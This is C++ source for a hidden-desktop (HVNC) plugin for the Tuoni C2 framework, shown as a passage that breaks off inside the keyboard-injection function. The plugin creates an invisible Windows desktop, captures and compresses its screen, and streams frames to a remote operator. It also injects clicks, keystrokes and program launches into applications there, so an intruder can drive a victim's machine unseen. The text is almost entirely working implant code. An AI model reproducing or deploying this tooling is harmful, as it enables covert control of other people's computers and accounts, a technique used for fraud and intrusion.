/*
 * Tuoni HVNC Command Plugin — Windows Native Exec-Unit
 *
 * Creates a hidden Windows desktop, captures the screen using dirty-rect tile
 * detection with zlib-compatible compression, streams frames over the named
 * pipe, and receives mouse/keyboard/launch updates from the operator.
 *
 * Ported from the Clockwork C2 Nim agent HVNC implementation.
 *
 * Build: C++11, MinGW cross-compile, no external dependencies beyond
 *        exec-unit-utils and Win32 API.
 */

#include "../exec-unit-utils/CommunicationNamedPipesCommand.h"

#include <windows.h>

#include <cstdint>
#include <cstdlib>
#include <cstring>
#include <ctime>
#include <string>
#include <vector>
#include <atomic>
#include <mutex>
#include <thread>
#include <algorithm>
#include <sstream>

/* ── Win32 constants / types not always in MinGW lean headers ────────── */

#ifndef GENERIC_ALL
#define GENERIC_ALL 0x10000000
#endif
#ifndef PW_RENDERFULLCONTENT
#define PW_RENDERFULLCONTENT 0x0002
#endif
#ifndef GA_ROOT
#define GA_ROOT 2
#endif
#ifndef CWP_SKIPINVISIBLE
#define CWP_SKIPINVISIBLE 0x0001
#endif
#ifndef CWP_SKIPDISABLED
#define CWP_SKIPDISABLED 0x0002
#endif
#ifndef SWP_NOSIZE
#define SWP_NOSIZE 0x0001
#endif
#ifndef SWP_NOZORDER
#define SWP_NOZORDER 0x0004
#endif
#ifndef SWP_NOACTIVATE
#define SWP_NOACTIVATE 0x0010
#endif

static const UINT WM_MOUSEMOVE_MSG    = 0x0200;
static const UINT WM_LBUTTONDOWN_MSG  = 0x0201;
static const UINT WM_LBUTTONUP_MSG    = 0x0202;
static const UINT WM_LBUTTONDBLCLK_MSG= 0x0203;
static const UINT WM_RBUTTONDOWN_MSG  = 0x0204;
static const UINT WM_RBUTTONUP_MSG    = 0x0205;
static const UINT WM_MBUTTONDOWN_MSG  = 0x0207;
static const UINT WM_MBUTTONUP_MSG    = 0x0208;
static const UINT WM_MOUSEWHEEL_MSG   = 0x020A;
static const UINT WM_CONTEXTMENU_MSG  = 0x007B;
static const UINT WM_SYSCOMMAND_MSG   = 0x0112;
static const UINT WM_KEYDOWN_MSG      = 0x0100;
static const UINT WM_KEYUP_MSG        = 0x0101;
static const UINT WM_CHAR_MSG         = 0x0102;
static const UINT WM_ACTIVATE_MSG     = 0x0006;
static const UINT WM_MOUSEACTIVATE_MSG= 0x0021;
static const UINT WM_NCHITTEST_MSG    = 0x0084;
static const UINT WM_SETCURSOR_MSG    = 0x0020;
static const UINT WM_COPY_MSG         = 0x0301;
static const UINT WM_PASTE_MSG        = 0x0302;
static const UINT WM_CUT_MSG          = 0x0300;
static const UINT WM_UNDO_MSG         = 0x0304;
static const UINT EM_SETSEL_MSG       = 0x00B1;
#ifndef MN_GETHMENU
static const UINT MN_GETHMENU         = 0x01E1;
#endif
#ifndef MN_SELECTITEM
static const UINT MN_SELECTITEM       = 0x01E5;
#endif

static const WPARAM MK_LBUTTON_W      = 0x0001;
static const WPARAM MK_RBUTTON_W      = 0x0002;
static const WPARAM MK_MBUTTON_W      = 0x0010;
static const int WHEEL_DELTA_V        = 120;
static const int VK_RETURN_V          = 0x0D;
static const int SC_CLOSE_V           = 0xF060;
static const int SC_MINIMIZE_V        = 0xF020;
static const int SC_MAXIMIZE_V        = 0xF030;
static const int SC_RESTORE_V         = 0xF120;
static const int SC_TASKLIST_V        = 0xF130;
static const int HT_CLOSE_V           = 20;
static const int HT_MINBUTTON_V       = 8;
static const int HT_MAXBUTTON_V       = 9;
static const DWORD PROCESS_TERMINATE_V= 0x0001;

static const int MAX_FRAME_BYTES      = 10 * 1024 * 1024;

/* ── Minimal JSON helpers (no dependency) ────────────────────────────── */

namespace {

std::string jsonEscape(const std::string& s) {
    std::string out;
    out.reserve(s.size() + 8);
    for (char c : s) {
        switch (c) {
        case '"':  out += "\\\""; break;
        case '\\': out += "\\\\"; break;
        case '\n': out += "\\n";  break;
        case '\r': out += "\\r";  break;
        case '\t': out += "\\t";  break;
        default:
            if (static_cast<unsigned char>(c) < 0x20) {
                char buf[8];
                snprintf(buf, sizeof(buf), "\\u%04x", (unsigned)(unsigned char)c);
                out += buf;
            } else {
                out += c;
            }
        }
    }
    return out;
}

/* Extract a string value for a given key from a flat JSON object. */
std::string jsonStr(const std::string& json, const std::string& key) {
    std::string needle = "\"" + key + "\"";
    size_t pos = json.find(needle);
    if (pos == std::string::npos) return "";
    pos = json.find(':', pos + needle.size());
    if (pos == std::string::npos) return "";
    pos = json.find('"', pos + 1);
    if (pos == std::string::npos) return "";
    size_t end = json.find('"', pos + 1);
    if (end == std::string::npos) return "";
    return json.substr(pos + 1, end - pos - 1);
}

/* Extract an integer value for a given key from a flat JSON object. */
int jsonInt(const std::string& json, const std::string& key, int def = 0) {
    std::string needle = "\"" + key + "\"";
    size_t pos = json.find(needle);
    if (pos == std::string::npos) return def;
    pos = json.find(':', pos + needle.size());
    if (pos == std::string::npos) return def;
    ++pos;
    while (pos < json.size() && (json[pos] == ' ' || json[pos] == '\t')) ++pos;
    bool negative = false;
    if (pos < json.size() && json[pos] == '-') { negative = true; ++pos; }
    int val = 0;
    bool found = false;
    while (pos < json.size() && json[pos] >= '0' && json[pos] <= '9') {
        val = val * 10 + (json[pos] - '0');
        found = true;
        ++pos;
    }
    return found ? (negative ? -val : val) : def;
}

/* ── Base64 encoder ──────────────────────────────────────────────────── */

static const char b64Table[] =
    "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";

std::string base64Encode(const uint8_t* data, size_t len) {
    std::string out;
    out.reserve(((len + 2) / 3) * 4);
    for (size_t i = 0; i < len; i += 3) {
        uint32_t a = data[i];
        uint32_t b = (i + 1 < len) ? data[i + 1] : 0;
        uint32_t c = (i + 2 < len) ? data[i + 2] : 0;
        uint32_t triple = (a << 16) | (b << 8) | c;
        out += b64Table[(triple >> 18) & 0x3F];
        out += b64Table[(triple >> 12) & 0x3F];
        out += (i + 1 < len) ? b64Table[(triple >> 6) & 0x3F] : '=';
        out += (i + 2 < len) ? b64Table[triple & 0x3F] : '=';
    }
    return out;
}

/* ── Zlib STORED-block compression (no deflate, zlib-compatible) ────── */

uint32_t adler32(const uint8_t* data, size_t len) {
    uint32_t a = 1, b = 0;
    for (size_t i = 0; i < len; ++i) {
        a = (a + data[i]) % 65521;
        b = (b + a) % 65521;
    }
    return (b << 16) | a;
}

/*
 * Produce zlib-compatible output using STORED (uncompressed) deflate blocks.
 * Header: 0x78 0x01 (deflate, no dict, fastest)
 * Body: one or more stored blocks (BFINAL=0/1, BTYPE=00, LEN, NLEN, data)
 * Footer: Adler-32 of uncompressed data, big-endian.
 */
std::vector<uint8_t> zlibStore(const uint8_t* data, size_t len) {
    const size_t maxBlock = 65535;
    size_t numBlocks = (len == 0) ? 1 : (len + maxBlock - 1) / maxBlock;
    /* header(2) + per-block(5 each) + data(len) + adler32(4) */
    std::vector<uint8_t> out;
    out.reserve(2 + numBlocks * 5 + len + 4);

    /* zlib header */
    out.push_back(0x78);
    out.push_back(0x01);

    size_t offset = 0;
    for (size_t i = 0; i < numBlocks; ++i) {
        size_t blockLen = std::min(maxBlock, len - offset);
        bool isFinal = (i + 1 == numBlocks);
        out.push_back(isFinal ? 0x01 : 0x00); /* BFINAL | BTYPE=00 */
        uint16_t blen = static_cast<uint16_t>(blockLen);
        uint16_t nlen = static_cast<uint16_t>(~blen);
        out.push_back(static_cast<uint8_t>(blen & 0xFF));
        out.push_back(static_cast<uint8_t>((blen >> 8) & 0xFF));
        out.push_back(static_cast<uint8_t>(nlen & 0xFF));
        out.push_back(static_cast<uint8_t>((nlen >> 8) & 0xFF));
        out.insert(out.end(), data + offset, data + offset + blockLen);
        offset += blockLen;
    }

    /* Adler-32 checksum, big-endian */
    uint32_t chk = adler32(data, len);
    out.push_back(static_cast<uint8_t>((chk >> 24) & 0xFF));
    out.push_back(static_cast<uint8_t>((chk >> 16) & 0xFF));
    out.push_back(static_cast<uint8_t>((chk >> 8) & 0xFF));
    out.push_back(static_cast<uint8_t>(chk & 0xFF));

    return out;
}

/* ── Configuration parsing ───────────────────────────────────────────── */

struct HvncConfig {
    uint16_t tileSize;
    std::string process;
};

bool parseConfig(const std::vector<uint8_t>& bytes, HvncConfig& cfg) {
    if (bytes.size() < 4) return false;
    cfg.tileSize = static_cast<uint16_t>(bytes[0]) |
                   (static_cast<uint16_t>(bytes[1]) << 8);
    uint16_t plen = static_cast<uint16_t>(bytes[2]) |
                    (static_cast<uint16_t>(bytes[3]) << 8);
    if (cfg.tileSize < 32 || cfg.tileSize > 128) return false;
    if (bytes.size() < static_cast<size_t>(4 + plen)) return false;
    cfg.process.assign(reinterpret_cast<const char*>(&bytes[4]), plen);
    if (cfg.process.empty()) cfg.process = "explorer.exe";
    return true;
}

/* ── HVNC session state ──────────────────────────────────────────────── */

struct HvncSession {
    std::atomic<bool> stopped;
    HDESK hDesktop;
    HDESK hOrigDesktop;
    std::string desktopName;
    DWORD explorerPid;
    int tileSize;
    int32_t screenWidth;
    int32_t screenHeight;
    std::vector<uint8_t> prevPixels;
    int32_t prevWidth;
    int32_t prevHeight;
    int frameCount;
    HWND lastClickedHwnd;
    DWORD lastFullAt;
    int forcedFullFrames;

    HvncSession()
        : stopped(false), hDesktop(NULL), hOrigDesktop(NULL), explorerPid(0),
          tileSize(64), screenWidth(0), screenHeight(0),
          prevWidth(0), prevHeight(0), frameCount(0), lastClickedHwnd(NULL),
          lastFullAt(0), forcedFullFrames(0) {}
};

/* ── Window helpers ──────────────────────────────────────────────────── */

struct WinInfo {
    HWND hwnd;
    RECT rc;
};

bool isMenuWindow(HWND hwnd) {
    wchar_t buf[32];
    int n = GetClassNameW(hwnd, buf, 32);
    if (n != 6) return false;
    return buf[0]==L'#' && buf[1]==L'3' && buf[2]==L'2' &&
           buf[3]==L'7' && buf[4]==L'6' && buf[5]==L'8';
}

bool isDesktopShellWindow(HWND hwnd) {
    wchar_t buf[32];
    int n = GetClassNameW(hwnd, buf, 32);
    if (n <= 0) return false;
    std::wstring cn(buf, n);
    return cn == L"Progman" || cn == L"WorkerW";
}

bool isShellViewWindow(HWND hwnd) {
    HWND current = hwnd;
    for (int i = 0; i < 12 && current; ++i) {
        wchar_t buf[32];
        int n = GetClassNameW(current, buf, 32);
        if (n == 16) {
            std::wstring cn(buf, n);
            if (cn == L"SHELLDLL_DefView") return true;
        }
        current = GetParent(current);
    }
    return false;
}

LPARAM makeLParam(int lo, int hi) {
    return static_cast<LPARAM>((static_cast<int32_t>(hi) << 16) | (lo & 0xFFFF));
}

/* Find window at point using EnumDesktopWindows (not WindowFromPoint). */
struct HitData { int x, y; HWND found; };
static BOOL CALLBACK hitTestCb(HWND hw, LPARAM lp) {
    HitData* d = reinterpret_cast<HitData*>(lp);
    if (IsWindowVisible(hw) && !IsIconic(hw)) {
        RECT rc;
        GetWindowRect(hw, &rc);
        if (d->x >= rc.left && d->x < rc.right &&
            d->y >= rc.top  && d->y < rc.bottom) {
            d->found = hw;
            return FALSE;
        }
    }
    return TRUE;
}

HWND findWindowAtPoint(HDESK hDesk, int x, int y) {
    HitData d = { x, y, NULL };
    EnumDesktopWindows(hDesk, hitTestCb, reinterpret_cast<LPARAM>(&d));
    return d.found;
}

struct CaptureWinList { std::vector<WinInfo> windows; };
static BOOL CALLBACK captureWinListCb(HWND hw, LPARAM lp) {
    if (IsWindowVisible(hw) && !IsIconic(hw)) {
        WinInfo wi;
        wi.hwnd = hw;
        GetWindowRect(hw, &wi.rc);
        reinterpret_cast<CaptureWinList*>(lp)->windows.push_back(wi);
    }
    return TRUE;
}

static BOOL CALLBACK minimizeAllCb(HWND hw, LPARAM) {
    if (IsWindowVisible(hw) && !isDesktopShellWindow(hw))
        PostMessageW(hw, 0x0112, 0xF020, 0);
    return TRUE;
}

static BOOL CALLBACK restoreAllCb(HWND hw, LPARAM) {
    if (IsIconic(hw))
        PostMessageW(hw, 0x0112, 0xF120, 0);
    return TRUE;
}

struct FirstVisData { HWND found; };
static BOOL CALLBACK firstVisCb(HWND hw, LPARAM lp) {
    if (IsWindowVisible(hw) && !IsIconic(hw)) {
        reinterpret_cast<FirstVisData*>(lp)->found = hw;
        return FALSE;
    }
    return TRUE;
}

HWND findFirstVisible(HDESK hDesk) {
    FirstVisData d = { NULL };
    EnumDesktopWindows(hDesk, firstVisCb, reinterpret_cast<LPARAM>(&d));
    return d.found;
}

struct TrayData { HWND found; };
static BOOL CALLBACK trayCb(HWND hw, LPARAM lp) {
    wchar_t buf[32];
    int n = GetClassNameW(hw, buf, 32);
    if (n > 0) {
        std::wstring cn(buf, n);
        if (cn == L"Shell_TrayWnd") {
            reinterpret_cast<TrayData*>(lp)->found = hw;
            return FALSE;
        }
    }
    return TRUE;
}

HWND findShellTrayWnd(HDESK hDesk) {
    TrayData d = { NULL };
    EnumDesktopWindows(hDesk, trayCb, reinterpret_cast<LPARAM>(&d));
    return d.found;
}

HWND walkToDeepestChild(HWND parent, POINT pt) {
    HWND target = parent;
    for (int i = 0; i < 20; ++i) {
        POINT cp = pt;
        ScreenToClient(target, &cp);
        HWND child = ChildWindowFromPointEx(target, cp,
                                            CWP_SKIPINVISIBLE | CWP_SKIPDISABLED);
        if (!child || child == target) break;
        target = child;
    }
    return target;
}

bool launchOnDesktop(const std::string& cmdLine, const std::string& deskName) {
    STARTUPINFOW si;
    PROCESS_INFORMATION pi;
    ZeroMemory(&si, sizeof(si));
    ZeroMemory(&pi, sizeof(pi));
    si.cb = sizeof(si);

    int deskWLen = MultiByteToWideChar(CP_UTF8, 0, deskName.c_str(), -1, NULL, 0);
    std::vector<wchar_t> deskW(deskWLen);
    MultiByteToWideChar(CP_UTF8, 0, deskName.c_str(), -1, &deskW[0], deskWLen);
    si.lpDesktop = &deskW[0];

    int cmdWLen = MultiByteToWideChar(CP_UTF8, 0, cmdLine.c_str(), -1, NULL, 0);
    std::vector<wchar_t> cmdW(cmdWLen);
    MultiByteToWideChar(CP_UTF8, 0, cmdLine.c_str(), -1, &cmdW[0], cmdWLen);

    BOOL ok = CreateProcessW(NULL, &cmdW[0], NULL, NULL, FALSE, 0,
                             NULL, NULL, &si, &pi);
    if (ok) {
        CloseHandle(pi.hProcess);
        CloseHandle(pi.hThread);
        return true;
    }
    return false;
}

/* Caption button detection (DPI-aware) */
WPARAM captionCommand(HWND hwnd, int x, int y, LPARAM screenLp) {
    LRESULT hit = SendMessageW(hwnd, WM_NCHITTEST_MSG, 0, screenLp);
    switch (hit) {
    case HT_CLOSE_V:    return SC_CLOSE_V;
    case HT_MINBUTTON_V: return SC_MINIMIZE_V;
    case HT_MAXBUTTON_V: return IsZoomed(hwnd) ? SC_RESTORE_V : SC_MAXIMIZE_V;
    default: break;
    }
    LONG style = GetWindowLongW(hwnd, GWL_STYLE);
    if ((style & 0x00C80000L) != 0x00C80000L) return 0; /* WS_CAPTION | WS_SYSMENU */
    RECT rc;
    if (!GetWindowRect(hwnd, &rc)) return 0;

    /* GetDpiForWindow may not exist on older MinGW; use a function pointer. */
    typedef UINT (WINAPI *GetDpiForWindowFn)(HWND);
    static GetDpiForWindowFn pGetDpiForWindow = reinterpret_cast<GetDpiForWindowFn>(
        reinterpret_cast<void*>(GetProcAddress(GetModuleHandleW(L"user32.dll"), "GetDpiForWindow")));
    int dpi = 96;
    if (pGetDpiForWindow) dpi = static_cast<int>(pGetDpiForWindow(hwnd));
    if (dpi < 96) dpi = 96;

    int buttonW = 46 * dpi / 96;
    int smCx = GetSystemMetrics(SM_CXSIZE);
    if (buttonW < smCx) buttonW = smCx;
    int buttonH = 30 * dpi / 96;
    int smCy = GetSystemMetrics(SM_CYSIZE);
    if (buttonH < smCy) buttonH = smCy;

    if (y < rc.top || y >= rc.top + buttonH ||
        x < rc.right - 3 * buttonW || x >= rc.right)
        return 0;
    if (x >= rc.right - buttonW) return SC_CLOSE_V;
    if (x >= rc.right - 2 * buttonW) {
        if (style & 0x00010000L) /* WS_MAXIMIZEBOX */
            return IsZoomed(hwnd) ? SC_RESTORE_V : SC_MAXIMIZE_V;
        return 0;
    }
    if (style & 0x00020000L) /* WS_MINIMIZEBOX */
        return SC_MINIMIZE_V;
    return 0;
}

/* ── Screen capture (runs in a temporary thread) ─────────────────────── */

struct CaptureResult {
    std::vector<uint8_t> pixels;
    int32_t width;
    int32_t height;
    bool ok;
};

struct CaptureParams {
    HDESK hDesktop;
    CaptureResult* result;
};

static DWORD WINAPI captureThreadProc(LPVOID param) {
    CaptureParams* cp = reinterpret_cast<CaptureParams*>(param);
    CaptureResult& res = *cp->result;
    res.ok = false;
    res.pixels.clear();
    res.width = 0;
    res.height = 0;

    if (!SetThreadDesktop(cp->hDesktop)) return 0;

    int w = GetSystemMetrics(SM_CXSCREEN);
    int h = GetSystemMetrics(SM_CYSCREEN);
    if (w <= 0 || h <= 0) return 0;

    HDC hScreenDC = GetDC(NULL);
    if (!hScreenDC) return 0;
    HDC hMemDC = CreateCompatibleDC(hScreenDC);
    if (!hMemDC) { ReleaseDC(NULL, hScreenDC); return 0; }
    HBITMAP hBitmap = CreateCompatibleBitmap(hScreenDC, w, h);
    if (!hBitmap) { DeleteDC(hMemDC); ReleaseDC(NULL, hScreenDC); return 0; }
    HGDIOBJ oldBmp = SelectObject(hMemDC, hBitmap);
    if (!oldBmp) {
        DeleteObject(hBitmap); DeleteDC(hMemDC); ReleaseDC(NULL, hScreenDC);
        return 0;
    }

    /* Black background — desktop shell renders black on hidden desktops */
    PatBlt(hMemDC, 0, 0, w, h, BLACKNESS);

    /* Enumerate visible windows on the hidden desktop, back to front */
    CaptureWinList wl;
    EnumDesktopWindows(cp->hDesktop, captureWinListCb, reinterpret_cast<LPARAM>(&wl));

    /* Paint windows back-to-front (last in Z is first enumerated, so reverse) */
    for (int i = static_cast<int>(wl.windows.size()) - 1; i >= 0; --i) {
        const WinInfo& wi = wl.windows[i];
        if (isDesktopShellWindow(wi.hwnd)) continue;
        int ww = wi.rc.right - wi.rc.left;
        int wh = wi.rc.bottom - wi.rc.top;
        if (ww <= 0 || wh <= 0) continue;
        HDC wDC = CreateCompatibleDC(hScreenDC);
        if (!wDC) continue;
        HBITMAP wBmp = CreateCompatibleBitmap(hScreenDC, ww, wh);
        if (wBmp) {
            HGDIOBJ oldWBmp = SelectObject(wDC, wBmp);
            if (oldWBmp) {
                if (PrintWindow(wi.hwnd, wDC, PW_RENDERFULLCONTENT))
                    BitBlt(hMemDC, wi.rc.left, wi.rc.top, ww, wh, wDC, 0, 0, SRCCOPY);
                SelectObject(wDC, oldWBmp);
            }
            DeleteObject(wBmp);
        }
        DeleteDC(wDC);
    }

    /* Read pixels */
    int pixelSize = w * h * 4;
    res.pixels.resize(pixelSize);

    BITMAPINFO bmi;
    ZeroMemory(&bmi, sizeof(bmi));
    bmi.bmiHeader.biSize = sizeof(BITMAPINFOHEADER);
    bmi.bmiHeader.biWidth = w;
    bmi.bmiHeader.biHeight = -h; /* top-down */
    bmi.bmiHeader.biPlanes = 1;
    bmi.bmiHeader.biBitCount = 32;
    bmi.bmiHeader.biCompression = BI_RGB;

    SelectObject(hMemDC, oldBmp);
    int lines = GetDIBits(hMemDC, hBitmap, 0, h,
                          res.pixels.data(), &bmi, DIB_RGB_COLORS);

    DeleteObject(hBitmap);
    DeleteDC(hMemDC);
    ReleaseDC(NULL, hScreenDC);

    if (lines != h) { res.pixels.clear(); return 0; }
    res.width = w;
    res.height = h;
    res.ok = true;
    return 0;
}

CaptureResult captureDesktop(HDESK hDesk) {
    CaptureResult result;
    CaptureParams params = { hDesk, &result };
    HANDLE hThread = CreateThread(NULL, 0, captureThreadProc, &params, 0, NULL);
    if (hThread) {
        WaitForSingleObject(hThread, 10000);
        CloseHandle(hThread);
    }
    return result;
}

/* ── Mouse injection (runs in a temporary thread) ────────────────────── */

struct MouseParams {
    HDESK hDesktop;
    int x, y;
    std::string button;
    std::string action;
    int scrollDelta;
    int sx, sy; /* drag start */
    HWND* lastClickedHwnd; /* shared with session */
    int* forcedFullFrames;
};

static DWORD WINAPI mouseThreadProc(LPVOID param) {
    MouseParams* mp = reinterpret_cast<MouseParams*>(param);
    if (!SetThreadDesktop(mp->hDesktop)) return 0;

    int px = mp->x, py = mp->y;
    POINT pt = { px, py };
    const std::string& btn = mp->button;
    const std::string& act = mp->action;

    /* Move events — lightweight */
    if (act == "move") {
        HWND hw = findWindowAtPoint(mp->hDesktop, px, py);
        if (hw) {
            HWND target = walkToDeepestChild(hw, pt);
            POINT cp = pt;
            ScreenToClient(target, &cp);
            LPARAM lp = makeLParam(cp.x, cp.y);
            LPARAM screenLp = makeLParam(px, py);
            LRESULT hitTest = SendMessageW(target, WM_NCHITTEST_MSG, 0, screenLp);
            SendMessageW(target, WM_SETCURSOR_MSG, (WPARAM)target,
                         (LPARAM)((hitTest & 0xFFFF) | (WM_MOUSEMOVE_MSG << 16)));
            PostMessageW(target, WM_MOUSEMOVE_MSG, 0, lp);
        }
        return 0;
    }

    HWND hwnd = findWindowAtPoint(mp->hDesktop, px, py);
    if (!hwnd) return 0;

    HWND topWnd = GetAncestor(hwnd, GA_ROOT);
    HWND activateWnd = topWnd ? topWnd : hwnd;
    if (IsIconic(activateWnd)) return 0;

    bool isMenu = isMenuWindow(hwnd);
    HWND target = isMenu ? hwnd : walkToDeepestChild(hwnd, pt);

    DWORD targetTid = GetWindowThreadProcessId(target, NULL);
    DWORD myTid = GetCurrentThreadId();
    bool attached = targetTid && targetTid != myTid;
    if (attached) AttachThreadInput(myTid, targetTid, TRUE);

    if (!isMenu) {
        BringWindowToTop(activateWnd);
        SetForegroundWindow(activateWnd);
        SetActiveWindow(activateWnd);
        SetFocus(target);
    }
    *mp->lastClickedHwnd = target;

    POINT cp = pt;
    ScreenToClient(target, &cp);
    LPARAM lp = makeLParam(cp.x, cp.y);
    LPARAM screenLp = makeLParam(px, py);

    if (!isMenu) {
        SendMessageW(target, WM_MOUSEACTIVATE_MSG, (WPARAM)activateWnd,
                     makeLParam(1, WM_LBUTTONDOWN_MSG));
        LRESULT hitTest = SendMessageW(target, WM_NCHITTEST_MSG, 0, screenLp);
        SendMessageW(target, WM_SETCURSOR_MSG, (WPARAM)target,
                     (LPARAM)((hitTest & 0xFFFF) | (WM_MOUSEMOVE_MSG << 16)));
    }
    PostMessageW(target, WM_MOUSEMOVE_MSG, 0, lp);
    Sleep(isMenu ? 100 : 10);

    WPARAM capCmd = (!isMenu && act == "click" && btn == "left")
                    ? captionCommand(activateWnd, px, py, screenLp) : 0;

    if (capCmd) {
        PostMessageW(activateWnd, WM_SYSCOMMAND_MSG, capCmd, 0);
        *mp->lastClickedHwnd = NULL;
    } else if (isMenu && act == "click" && btn == "left") {
        HMENU hMenu = (HMENU)SendMessageW(target, MN_GETHMENU, 0, 0);
        int itemIdx = -1;
        if (hMenu) {
            int count = GetMenuItemCount(hMenu);
            if (count > 0 && count <= 256) {
                for (int i = 0; i < count; ++i) {
                    RECT ir;
                    if (GetMenuItemRect(NULL, hMenu, i, &ir) &&
                        px >= ir.left && px < ir.right &&
                        py >= ir.top  && py < ir.bottom) {
                        itemIdx = i;
                        break;
                    }
                }
            }
        }
        if (itemIdx >= 0) {
            SendMessageW(target, MN_SELECTITEM, itemIdx, 0);
            Sleep(50);
            PostMessageW(target, WM_KEYDOWN_MSG, VK_RETURN_V, 1);
            PostMessageW(target, WM_KEYUP_MSG, VK_RETURN_V, 0);
        } else {
            PostMessageW(target, WM_LBUTTONDOWN_MSG, MK_LBUTTON_W, lp);
            PostMessageW(target, WM_LBUTTONUP_MSG, 0, lp);
        }
    } else if (act == "click") {
        if (btn == "left") {
            PostMessageW(target, WM_LBUTTONDOWN_MSG, MK_LBUTTON_W, lp);
            Sleep(30);
            PostMessageW(target, WM_LBUTTONUP_MSG, 0, lp);
        } else if (btn == "right") {
            if (isShellViewWindow(target)) {
                PostMessageW(target, WM_RBUTTONDOWN_MSG, MK_RBUTTON_W, lp);
                Sleep(30);
                PostMessageW(target, WM_RBUTTONUP_MSG, 0, lp);
            } else {
                PostMessageW(target, WM_CONTEXTMENU_MSG, (WPARAM)target, screenLp);
            }
            if (mp->forcedFullFrames) *mp->forcedFullFrames = 3;
        } else if (btn == "middle") {
            PostMessageW(target, WM_MBUTTONDOWN_MSG, MK_MBUTTON_W, lp);
            Sleep(30);
            PostMessageW(target, WM_MBUTTONUP_MSG, 0, lp);
        }
    } else if (act == "dblclick") {
        PostMessageW(target, WM_LBUTTONDOWN_MSG, MK_LBUTTON_W, lp);
        Sleep(20);
        PostMessageW(target, WM_LBUTTONUP_MSG, 0, lp);
        Sleep(20);
        PostMessageW(target, WM_LBUTTONDBLCLK_MSG, MK_LBUTTON_W, lp);
        Sleep(20);
        PostMessageW(target, WM_LBUTTONUP_MSG, 0, lp);
    } else if (act == "down") {
        if (btn == "left") PostMessageW(target, WM_LBUTTONDOWN_MSG, MK_LBUTTON_W, lp);
        else if (btn == "right") PostMessageW(target, WM_RBUTTONDOWN_MSG, MK_RBUTTON_W, lp);
        else if (btn == "middle") PostMessageW(target, WM_MBUTTONDOWN_MSG, MK_MBUTTON_W, lp);
    } else if (act == "up") {
        if (btn == "left") PostMessageW(target, WM_LBUTTONUP_MSG, 0, lp);
        else if (btn == "right") PostMessageW(target, WM_RBUTTONUP_MSG, 0, lp);
        else if (btn == "middle") PostMessageW(target, WM_MBUTTONUP_MSG, 0, lp);
    } else if (act == "scroll") {
        WPARAM wp = (WPARAM)((int32_t)(mp->scrollDelta * WHEEL_DELTA_V) << 16);
        PostMessageW(target, WM_MOUSEWHEEL_MSG, wp, screenLp);
    } else if (act == "drag") {
        int dx = px - mp->sx;
        int dy = py - mp->sy;
        RECT wndRc;
        GetWindowRect(activateWnd, &wndRc);
        SetWindowPos(activateWnd, NULL, wndRc.left + dx, wndRc.top + dy,
                     0, 0, SWP_NOSIZE | SWP_NOZORDER | SWP_NOACTIVATE);
        POINT startCp = { mp->sx, mp->sy };
        ScreenToClient(target, &startCp);
        LPARAM startLp = makeLParam(startCp.x, startCp.y);
        PostMessageW(target, WM_LBUTTONDOWN_MSG, MK_LBUTTON_W, startLp);
        Sleep(20);
        for (int i = 1; i <= 5; ++i) {
            int mx = mp->sx + (px - mp->sx) * i / 5;
            int my = mp->sy + (py - mp->sy) * i / 5;
            POINT mvp = { mx, my };
            ScreenToClient(target, &mvp);
            PostMessageW(target, WM_MOUSEMOVE_MSG, MK_LBUTTON_W,
                         makeLParam(mvp.x, mvp.y));
            Sleep(15);
        }
        PostMessageW(target, WM_LBUTTONUP_MSG, 0, lp);
    }

    if (attached) AttachThreadInput(myTid, targetTid, FALSE);
    return 0;
}

/* ── Keyboard injection (runs in a temporary thread) ─────────────────── */

struct KeyParams {
    HDESK hDesktop;
    int vkCode;
    int modifiers; /* 1=ctrl 2=shift 4=alt 8=win */
    std::string action;
    std::string unicodeChar;
    std::string desktopName;
    HWND* lastClickedHwnd;
};

static DWORD WINAPI keyThreadProc(LPVOID param) {
    KeyParams* kp = reinterpret_cast<KeyParams*>(param);
    if (!SetThreadDesktop(kp->hDesktop)) return 0;

    bool hasCtrl  = (kp->modifiers & 1) != 0;
    bool hasShift = (kp->modifiers & 2) != 0;
    bool hasAlt   = (kp->modifiers & 4) != 0;
    bool hasWin   = (kp->modifiers & 8) != 0;

    /* Win key alone → Start menu */
    if (kp->vkCode == 0x5B && kp->modifiers == 0) {
        HWND tray = findShellTrayWnd(kp->hDesktop);
        if (tray) PostMessageW(tray, WM_SYSCOMMAND_MSG, SC_TASKLIST_V, 0);
        return 0;
    }

    /* Shell shortcuts (Win+E, Win+R, Win+D, Win+Shift+M) */
    if (hasWin && !hasCtrl && !hasShift && !hasAlt) {
        int vk = kp->vkCode;
        if (!kp->unicodeChar.empty()) {
            vk = VkKeyScanW(static_cast<wchar_t>(kp->unicodeChar[0])) & 0xFF;
        }
        if (vk == 0x45) { /* E */
            launchOnDesktop("explorer.exe /e,C:\\", kp->desktopName);
            *kp->lastClickedHwnd = NULL;
            return 0;
        }
        if (vk == 0x52) { /* R */
            launchOnDesktop("rundll32.exe shell32.dll,#61", kp->desktopName);
            *kp->lastClickedHwnd = NULL;
            return 0;
        }
        if (vk == 0x44) { /* D - minimize all */
            EnumDesktopWindows(kp->hDesktop, minimizeAllCb, 0);
            return 0;
        }
    }
    if (hasWin && hasShift && !hasCtrl && !hasAlt) {
        int vk = kp->vkCode;
        if (!kp->unicodeChar.empty())
            vk = VkKeyScanW(static_cast<wchar_t>(kp->unicodeChar[0])) & 0xFF;
        if (vk == 0x4D) { /* Win+Shift+M: restore all */
            EnumDesktopWindows(kp->hDesktop, restoreAllCb, 0);
            return 0;
        }
    }

    /* Find target window */
    HWND hwnd = *kp->lastClickedHwnd;
    if (!hwnd || !IsWindow(hwnd) || IsIconic(hwnd))
        hwnd = findFirstVisible(kp->hDesktop);
    if (!hwnd) return 0;

    /* Resolve focused control */
    HWND root = GetAncestor(hwnd, GA_ROOT);
    DWORD ownerTid = GetWindowThreadProcessId(hwnd, NULL);
    if (ownerTid) {
        GUITHREADINFO gui;
        ZeroMemory(&gui, sizeof(gui));
        gui.cbSize = sizeof(gui);
        if (GetGUIThreadInfo(ownerTid, &gui) && gui.hwndFocus &&
            IsWindow(gui.hwndFocus) &&
            GetAncestor(gui.hwndFocus, GA_ROOT) == root)
            hwnd = gui.hwndFocus;
    }

    DWORD targetTid = GetWindowThreadProcessId(hwnd, NULL);
    DWORD myTid = GetCurrentThreadId();
    bool attached = targetTid && targetTid != myTid;
    if (attached) AttachThreadInput(myTid, targetTid, TRUE);
    if (GetFocus() != hwnd) {
        SetForegroundWindow(GetAncestor(hwnd, GA_ROOT));
        SetFocus(hwnd);
    }
    *kp->lastClickedHwnd = hwnd;

